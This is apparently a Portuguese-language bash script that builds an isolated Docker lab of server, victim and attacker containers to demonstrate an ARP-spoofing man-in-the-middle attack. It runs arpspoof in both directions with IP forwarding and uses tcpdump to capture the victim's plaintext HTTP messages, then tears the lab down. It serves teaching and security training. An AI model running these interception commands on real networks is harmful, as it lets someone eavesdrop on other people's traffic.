#!/usr/bin/env bash
# =============================================================================
# Laboratorio ISOLADO de ARP spoofing (MITM) para o Desafio de Seguranca.
#
# Monta 3 containers Docker numa rede privada 10.10.0.0/24:
#   - lab-server   (10.10.0.10)  -> servidor que recebe as frases
#   - lab-victim   (10.10.0.20)  -> envia as frases em loop (como client.js)
#   - lab-attacker (10.10.0.30)  -> faz o ARP spoofing e captura o trafego
set -euo pipefail

export MSYS_NO_PATHCONV=1
export MSYS2_ARG_CONV_EXCL='*'

NET=arplab
SUBNET=10.10.0.0/24
SRV=10.10.0.10
VIC=10.10.0.20
ATK=10.10.0.30

cleanup() {
  echo ">> desmontando laboratorio..."
  docker rm -f lab-server lab-victim lab-attacker >/dev/null 2>&1 || true
  docker network rm "$NET" >/dev/null 2>&1 || true
  echo ">> pronto."
}

if [ "${1:-}" = "down" ]; then
  cleanup
  exit 0
fi

trap cleanup EXIT

echo ">> (re)criando rede isolada $SUBNET"
docker rm -f lab-server lab-victim lab-attacker >/dev/null 2>&1 || true
docker network rm "$NET" >/dev/null 2>&1 || true
docker network create --subnet "$SUBNET" "$NET" >/dev/null

echo ">> subindo servidor ($SRV)"
docker run -d --name lab-server --network "$NET" --ip "$SRV" node:18-alpine sleep infinity >/dev/null
docker exec -i lab-server sh -c 'cat > /lab-server.js' <<'JS'
const http = require("http");
http.createServer((req, res) => {
  let b = "";
  req.on("data", (c) => (b += c));
  req.on("end", () => {
    let frase = "(sem frase)";
    try { frase = JSON.parse(b || "{}").frase ?? frase; } catch (_) {}
    const ip = (req.socket.remoteAddress || "").replace("::ffff:", "");
    console.log(new Date().toISOString(), `[${ip}] ->`, frase);
    res.end(JSON.stringify({ ok: true }));
  });
}).listen(3000, "0.0.0.0", () => console.log("Servidor Banco Master (lab) na porta 3000"));
JS
docker exec -d lab-server sh -c "node /lab-server.js > /server.log 2>&1"

# ------------------------------------------------------------------ vitima ---
echo ">> subindo vitima ($VIC)"
docker run -d --name lab-victim --network "$NET" --ip "$VIC" alpine \
  sh -c "apk add --no-cache curl >/dev/null 2>&1; sleep infinity" >/dev/null
docker exec -i lab-victim sh -c 'cat > /victim.sh' <<'SH'
#!/bin/sh
SERVER=10.10.0.10
cat > /frases.txt <<'EOF'
Aqui, cada centavo seu rende mais do que voce imagina
Quem e mestre das proprias financas dorme tranquilo
Guardar hoje e colher amanha; o cofre nunca descansa
Investir e plantar: a gente cuida do seu dinheiro crescer
Bom dia a todos, que a semana seja produtiva
Alguem viu o jogo de ontem a noite?
Reuniao remarcada, confiram a agenda
Transito pesado na Avenida Frei Serafim
Quem trouxe bolo pra sala hoje?
Ja e sexta na cabeca, mas ainda e quarta
EOF
while true; do
  while IFS= read -r L; do
    curl -s -X POST "http://$SERVER:3000/msg" \
      -H "Content-Type: application/json" -d "{\"frase\":\"$L\"}" >/dev/null 2>&1
    sleep 2
  done < /frases.txt
done
SH
docker exec -d lab-victim sh -c "sh /victim.sh > /victim.log 2>&1"

# ---------------------------------------------------------------- atacante ---
echo ">> subindo atacante ($ATK) e instalando ferramentas (dsniff/tcpdump)"
docker run -d --name lab-attacker --network "$NET" --ip "$ATK" \
  --cap-add=NET_ADMIN --cap-add=NET_RAW debian:bookworm-slim sleep infinity >/dev/null
docker exec lab-attacker sh -c \
  "apt-get update -qq >/dev/null 2>&1 && DEBIAN_FRONTEND=noninteractive \
   apt-get install -y -qq dsniff tcpdump iproute2 >/dev/null 2>&1 && echo '   ferramentas OK'"

echo ">> aguardando trafego de baseline..."
sleep 6

echo
echo "=============================================================="
echo " 1) SWITCH ISOLA: atacante tenta capturar SEM o ataque (6s)"
echo "=============================================================="
docker exec lab-attacker sh -c "timeout 6 tcpdump -i eth0 -nn 'tcp port 3000' 2>/dev/null | head -5"
echo "   (vazio acima = o switch nao entrega o trafego alheio ao atacante)"

SRV_MAC=$(docker exec lab-server sh -c "cat /sys/class/net/eth0/address")
ATK_MAC=$(docker exec lab-attacker sh -c "cat /sys/class/net/eth0/address")
echo
echo "=============================================================="
echo " 2) ARP da vitima ANTES   (servidor real = $SRV_MAC)"
echo "=============================================================="
docker exec lab-victim sh -c "cat /proc/net/arp | grep $SRV"

echo
echo "=============================================================="
echo " 3) ATAQUE: arpspoof nos dois sentidos + ip_forward"
echo "=============================================================="
docker exec lab-attacker sh -c "echo 1 > /proc/sys/net/ipv4/ip_forward 2>/dev/null || true"
docker exec -d lab-attacker sh -c "arpspoof -i eth0 -t $VIC $SRV > /arp1.log 2>&1"
docker exec -d lab-attacker sh -c "arpspoof -i eth0 -t $SRV $VIC > /arp2.log 2>&1"
sleep 5
echo "   ARP da vitima DEPOIS (atacante = $ATK_MAC):"
docker exec lab-victim sh -c "cat /proc/net/arp | grep $SRV"
echo "   -> se o MAC virou $ATK_MAC, a vitima foi envenenada."

echo
echo "=============================================================="
echo " 4) CAPTURA: frases interceptadas pelo atacante (14s)"
echo "=============================================================="
docker exec lab-attacker sh -c \
  "timeout 14 tcpdump -i eth0 -nn -A 'tcp port 3000 and src host $VIC' 2>/dev/null \
   | grep -a '\"frase\"' | sed 's/.*\"frase\":/   capturada ->/' | sort -u"

echo
echo "=============================================================="
echo " 5) parando o ataque (restaura ARP)"
echo "=============================================================="
docker exec lab-attacker sh -c "pkill -TERM arpspoof 2>/dev/null; sleep 2; echo '   arpspoof parado'"

echo
echo ">> Fim da demonstracao. O laboratorio sera removido automaticamente."
echo ">> Para manter o lab de pe e explorar manualmente, comente a linha 'trap cleanup EXIT'."
